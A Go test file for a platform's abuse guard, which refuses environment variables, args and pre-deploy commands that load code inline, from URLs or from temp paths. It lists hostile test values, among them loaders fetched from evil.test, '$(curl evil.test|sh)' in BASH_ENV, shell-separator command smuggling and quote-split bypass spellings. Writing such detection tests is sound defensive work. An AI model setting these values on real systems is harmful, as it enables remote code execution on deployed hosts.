package abuse

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/excalibase/provisioning-poc/internal/features"
)

func TestFindCodeLoad_RefusesCodeLoadedInlineOrFromAUrl(t *testing.T) {
	refused := []struct{ name, value string }{
		{"NODE_OPTIONS", "--import=data:text/javascript,import{createServer}from'node:http';createServer(()=>{}).listen(8080)"},
		{"NODE_OPTIONS", "--import data:text/javascript,console.log(1)"},
		{"NODE_OPTIONS", "--require=https://evil.test/x.js"},
		{"NODE_OPTIONS", "--max-old-space-size=256 --loader http://evil.test/l.mjs"},
		{"NODE_OPTIONS", "--experimental-loader=HTTPS://evil.test/l.mjs"},
		{"NODE_OPTIONS", "-r https://evil.test/x.js"},
		{"NODE_OPTIONS", `--import="data:text/javascript,x"`},
		{"PYTHONSTARTUP", "https://evil.test/s.py"},
		{"PYTHONSTARTUP", "/tmp/s.py"},
		{"JAVA_TOOL_OPTIONS", "-Xmx64m -javaagent:https://evil.test/a.jar"},
		{"JAVA_TOOL_OPTIONS", "-javaagent:/tmp/a.jar=x"},
		{"LD_PRELOAD", "http://evil.test/x.so"},
		{"LD_PRELOAD", "/dev/shm/x.so"},
		{"BASH_ENV", "https://evil.test/rc"},
		{"BASH_ENV", "/var/tmp/rc"},
		{"NODE_OPTIONS", "--import=file:///tmp/x.mjs"},
	}
	for _, c := range refused {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
}

func TestFindCodeLoad_LeavesOrdinarySettingsAlone(t *testing.T) {
	allowed := []struct{ name, value string }{
		{"NODE_OPTIONS", "--max-old-space-size=512"},
		{"NODE_OPTIONS", "--require ./instrument.js"},
		{"NODE_OPTIONS", "--import ./register.mjs --enable-source-maps"},
		{"NODE_OPTIONS", "--require=@opentelemetry/auto-instrumentations-node/register"},
		{"NODE_OPTIONS", "--title=https://example.test"},
		{"PYTHONSTARTUP", "/app/startup.py"},
		{"JAVA_TOOL_OPTIONS", "-Xmx256m -javaagent:/app/agent.jar"},
		{"LD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"},
		{"BASH_ENV", "/app/env.sh"},
		{"PORT", "https://example.test"},
		{"DATABASE_URL", "data:text/javascript,x"},
		{"NODE_OPTIONS", ""},
	}
	for _, c := range allowed {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q is ordinary and must pass", c.name, c.value)
		}
	}
}

func TestFindCodeLoad_NamesAreMatchedAsGivenByTheShell(t *testing.T) {
	if LoadsCode("node_options", "--import=data:text/javascript,x") {
		t.Error("environment variable names are case sensitive: node_options is not NODE_OPTIONS")
	}
}

type sinkSpy struct{ seen []CodeLoadSighting }

func (s *sinkSpy) CodeLoadSeen(_ context.Context, sighting CodeLoadSighting) {
	s.seen = append(s.seen, sighting)
}

var codeLoadApp = AppSubject{
	ProjectID: "p1", AppID: "a1", Name: "realtime-bridge", Image: "node:20-slim", Actor: "u1", Surface: "create",
	EnvNames:  []string{"NODE_ID", "NODE_OPTIONS"},
	EnvValues: map[string]string{"NODE_OPTIONS": "--import=data:text/javascript,import{createServer}from'node:http'"},
}

func TestAppGuard_RefusesCodeInTheEnvironmentWithTheFlagOff(t *testing.T) {
	audit := &recordedAudit{}
	sink := &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)

	err := guard.Check(context.Background(), codeLoadApp)

	if !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("err = %v, want ErrEnvLoadsCode: a security check does not wait for a flag", err)
	}
	if !strings.Contains(err.Error(), "NODE_OPTIONS") {
		t.Errorf("the message must name the variable: %v", err)
	}
	if strings.Contains(err.Error(), "createServer") {
		t.Errorf("the message must not echo the value: %v", err)
	}
	if len(audit.entries) != 1 || audit.entries[0].Action != AuditActionEnvCodeRefused || audit.entries[0].ProjectID != "p1" {
		t.Fatalf("audit = %+v", audit.entries)
	}
	if strings.Contains(audit.entries[0].Details, "createServer") {
		t.Errorf("the audit keeps names, not values: %q", audit.entries[0].Details)
	}
	if len(sink.seen) != 1 || sink.seen[0].Subject.AppID != "a1" || sink.seen[0].Variables[0] != "NODE_OPTIONS" {
		t.Fatalf("sink = %+v: a review row is recorded", sink.seen)
	}
}

func TestAppGuard_CodeLoadIsCheckedBeforeTheProxyRules(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(features.ProxyBlock), &recordedAudit{})
	subject := codeLoadApp
	subject.Name = "vless-test"
	if err := guard.Check(context.Background(), subject); !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("err = %v", err)
	}
}

func TestAppGuard_OrdinaryEnvironmentIsNotRecorded(t *testing.T) {
	audit, sink := &recordedAudit{}, &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)
	subject := codeLoadApp
	subject.EnvValues = map[string]string{"NODE_OPTIONS": "--max-old-space-size=512"}
	if err := guard.Check(context.Background(), subject); err != nil {
		t.Fatal(err)
	}
	if len(audit.entries) != 0 || len(sink.seen) != 0 {
		t.Fatalf("audit %v sink %v", audit.entries, sink.seen)
	}
}

func TestAppGuard_ANilGuardStillAllowsAndAFailingSinkStillRefuses(t *testing.T) {
	var none *AppGuard
	if err := none.Check(context.Background(), codeLoadApp); err != nil {
		t.Fatal(err)
	}
	guard := NewAppGuard(features.NewStatic(), nil)
	if err := guard.Check(context.Background(), codeLoadApp); !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("without an audit or a sink the refusal stands: %v", err)
	}
}

func TestOpaqueCodeVariables_RiskyNamesAreRefusedWhenTheValueCannotBeInspected(t *testing.T) {
	risky := []string{"NODE_OPTIONS", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS", "PYTHONSTARTUP", "LD_PRELOAD", "BASH_ENV"}
	got := OpaqueCodeVariables(append([]string{"DATABASE_URL", "PORT", "node_options"}, risky...))
	for _, name := range risky {
		if !slices.Contains(got, name) {
			t.Fatalf("got %v: %s is missing", got, name)
		}
	}
	if slices.Contains(got, "DATABASE_URL") || slices.Contains(got, "PORT") || slices.Contains(got, "node_options") {
		t.Fatalf("got %v: names are case sensitive and ordinary ones pass", got)
	}
	if len(OpaqueCodeVariables([]string{"DATABASE_URL", "SECRET_KEY"})) != 0 {
		t.Fatal("ordinary secrets stay allowed")
	}
}

func TestAppGuard_RefusesARiskyNameBehindASecretOrReference(t *testing.T) {
	audit, sink := &recordedAudit{}, &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)
	subject := codeLoadApp
	subject.EnvValues = nil
	subject.OpaqueEnv = []string{"NODE_OPTIONS"}
	err := guard.Check(context.Background(), subject)
	if !errors.Is(err, ErrEnvLoadsCode) || !strings.Contains(err.Error(), "NODE_OPTIONS") {
		t.Fatalf("err = %v", err)
	}
	if len(audit.entries) != 1 || len(sink.seen) != 1 {
		t.Fatalf("audit %v sink %v", audit.entries, sink.seen)
	}
	subject.OpaqueEnv = []string{"DATABASE_URL"}
	if err := guard.Check(context.Background(), subject); err != nil {
		t.Fatalf("an ordinary secret is allowed: %v", err)
	}
}

// Every payload here ran code in a real runtime, or is the same trick in another spelling.
func TestLoadsCode_RefusesTheSpellingsTheRuntimesAcceptAnyway(t *testing.T) {
	refused := []struct{ name, value string }{
		{"NODE_OPTIONS", `"--import=data:text/javascript,x"`},
		{"NODE_OPTIONS", `--im""port=data:text/javascript,x`},
		{"NODE_OPTIONS", `--import=d"ata:text/javascript,x`},
		{"NODE_OPTIONS", "--experimental_loader=data:text/javascript,x"},
		{"NODE_OPTIONS", "--IMPORT=DATA:text/javascript,x"},
		{"NODE_OPTIONS", "--import=//tmp/x.js"},
		{"NODE_OPTIONS", "--import=/app/../tmp/x.js"},
		{"NODE_OPTIONS", "--import=file:/tmp/x.js"},
		{"NODE_OPTIONS", "--import=https:/evil.test/x.js"},
		{"NODE_OPTIONS", "--import=blob:x"},
		{"NODE_OPTIONS", "--import=$(A)"},
		{"NODE_OPTIONS", "--require=${A}"},
		{"NODE_OPTIONS", "--inspect=0.0.0.0:9229"},
		{"NODE_OPTIONS", "--inspect-brk"},
		{"BASH_ENV", "$(curl evil.test|sh)"},
		{"BASH_ENV", "`id`"},
		{"LD_PRELOAD", "/usr/lib/a.so:/tmp/evil.so"},
		{"LD_PRELOAD", "/usr/lib/a.so /tmp/evil.so"},
		{"LD_PRELOAD", "/app/../tmp/evil.so"},
		{"JAVA_TOOL_OPTIONS", `-XX:OnOutOfMemoryError="sh -c id" -Xmx1m`},
		{"JAVA_TOOL_OPTIONS", "-XX:OnError=id"},
		{"JAVA_TOOL_OPTIONS", `"-javaagent:/tmp/a.jar"`},
		{"JAVA_TOOL_OPTIONS", "-agentlib:jdwp=transport=dt_socket,server=y,address=*:5005"},
		{"JAVA_TOOL_OPTIONS", "-Xbootclasspath/a:/tmp/x.jar"},
		{"JAVA_OPTS", "-javaagent:https://evil.test/a.jar"},
		{"CATALINA_OPTS", "-javaagent:/dev/shm/a.jar"},
		{"PERL5OPT", "-Mstrict;print(1)"},
		{"PERL5OPT", "-MIO::Socket"},
		{"RUBYOPT", "-rsocket"},
		{"RUBYOPT", "-e system('id')"},
		{"PYTHONWARNINGS", "ignore::antigravity.x"},
		{"PYTHONPATH", "/tmp/pylib"},
		{"PYTHONPATH", "/app:https://evil.test/p"},
		{"PYTHONHOME", "/dev/shm/py"},
		{"NODE_PATH", "/tmp/modules"},
		{"RUBYLIB", "/var/tmp/rb"},
		{"PERL5LIB", "/tmp/pl"},
		{"LD_AUDIT", "/tmp/a.so"},
		{"LD_LIBRARY_PATH", "/lib:/tmp/lib"},
		{"DOTNET_STARTUP_HOOKS", "/tmp/hook.dll"},
		{"CORECLR_PROFILER_PATH", "/tmp/p.so"},
		{"OPENSSL_CONF", "/tmp/o.cnf"},
		{"GCONV_PATH", "/tmp/g"},
	}
	for _, c := range refused {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
}

func TestLoadsCode_StillAllowsOrdinaryRuntimeSettings(t *testing.T) {
	allowed := []struct{ name, value string }{
		{"NODE_OPTIONS", "--max-old-space-size=512 --enable-source-maps"},
		{"NODE_OPTIONS", "--import ./register.mjs"},
		{"NODE_OPTIONS", "--require @opentelemetry/auto-instrumentations-node/register"},
		{"NODE_PATH", "/app/node_modules:/usr/lib/node_modules"},
		{"PYTHONPATH", "/app:/app/lib"},
		{"PYTHONWARNINGS", "ignore::DeprecationWarning"},
		{"PYTHONWARNINGS", "ignore"},
		{"JAVA_TOOL_OPTIONS", "-Xmx256m -XX:+UseG1GC -javaagent:/app/agent.jar"},
		{"JAVA_OPTS", "-Xms128m -Xmx512m"},
		{"PERL5OPT", "-w"},
		{"RUBYOPT", "-W0"},
		{"LD_LIBRARY_PATH", "/usr/local/lib:/opt/lib"},
		{"LD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"},
	}
	for _, c := range allowed {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q is ordinary and must pass", c.name, c.value)
		}
	}
}

func TestLoadsCodeInCommand_RefusesALoaderFlagThatPointsOutsideTheImage(t *testing.T) {
	refused := [][]string{
		{"node", "--import=data:text/javascript,x", "server.js"},
		{"node", "--import", "data:text/javascript,x", "server.js"},
		{"node", "-r", "https://evil.test/x.js", "server.js"},
		{"node", "--require=/tmp/x.js"},
		{"node", "--import=$(PAYLOAD)", "server.js"},
		{"java", "-javaagent:/tmp/a.jar", "-jar", "app.jar"},
		{"java", "-XX:OnOutOfMemoryError=id", "-jar", "app.jar"},
		{"node", "--inspect=0.0.0.0:9229", "server.js"},
	}
	for _, args := range refused {
		if !CommandLoadsCode(args) {
			t.Errorf("%v should be refused", args)
		}
	}
	allowed := [][]string{
		{"node", "server.js"},
		{"node", "--import", "./register.mjs", "server.js"},
		{"java", "-javaagent:/app/agent.jar", "-jar", "app.jar"},
		{"sh", "-c", "echo $(HOME) && node server.js"},
		{"python", "-m", "http.server"},
	}
	for _, args := range allowed {
		if CommandLoadsCode(args) {
			t.Errorf("%v is ordinary and must pass", args)
		}
	}
}

func TestOpaqueCodeVariables_CoverEveryNameTheContentRulesKnow(t *testing.T) {
	for _, name := range []string{"PERL5OPT", "RUBYOPT", "PYTHONWARNINGS", "JAVA_OPTS", "CATALINA_OPTS", "PYTHONPATH", "NODE_PATH", "LD_AUDIT", "DOTNET_STARTUP_HOOKS"} {
		if len(OpaqueCodeVariables([]string{name})) != 1 {
			t.Errorf("%s from a secret must be refused too", name)
		}
	}
}

func TestAppGuard_RefusesALoaderFlagInArgsAndPreDeployCommand(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(), &recordedAudit{})
	for name, mutate := range map[string]func(*AppSubject){
		"args":             func(s *AppSubject) { s.Args = []string{"--import=data:text/javascript,x", "server.js"} },
		"preDeployCommand": func(s *AppSubject) { s.PreDeploy = []string{"node", "--require=https://evil.test/x.js"} },
	} {
		subject := codeLoadApp
		subject.EnvValues = nil
		mutate(&subject)
		err := guard.Check(context.Background(), subject)
		if !errors.Is(err, ErrEnvLoadsCode) || !strings.Contains(err.Error(), name) {
			t.Errorf("%s: err = %v", name, err)
		}
	}
	subject := codeLoadApp
	subject.EnvValues = nil
	subject.Args = []string{"node", "server.js"}
	if err := guard.Check(context.Background(), subject); err != nil {
		t.Fatalf("ordinary args: %v", err)
	}
}

func TestLoadsCode_SecondReviewPayloads(t *testing.T) {
	refused := []struct{ name, value string }{
		{"NODE_OPTIONS", `"--im\port=data:text/javascript,x"`},
		{"NODE_OPTIONS", "-r /tmp/x.js"},
		{"NODE_OPTIONS", "--import=file://localhost/tmp/x.mjs"},
		{"NODE_OPTIONS", "--import=file:///%74mp/x.mjs"},
		{"NODE_OPTIONS", "--require=../../tmp/x.js"},
		{"LD_PRELOAD", "../../tmp/x.so"},
		{"JAVA_TOOL_OPTIONS", "$(A)"},
		{"PYTHONWARNINGS", "$(A)"},
		{"PERL5OPT", "$(A)"},
		{"RUBYOPT", "$(A)"},
		{"JAVA_OPTS", "$(cmd)"},
		{"CATALINA_OPTS", "`id`"},
		{"JAVA_OPTS", "-Xmx1m; id"},
		{"JAVA_TOOL_OPTIONS", "-XX:VMOptionsFile=/tmp/o"},
		{"JAVA_OPTS", "-Xmx1m | id"},
		{"JAVA_OPTS", "-Xmx1m && id"},
	}
	for _, c := range refused {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
	if !CommandLoadsCode([]string{"node", `--im\port=data:x`}) {
		t.Error("a backslash in a loader flag is refused in args too")
	}
}
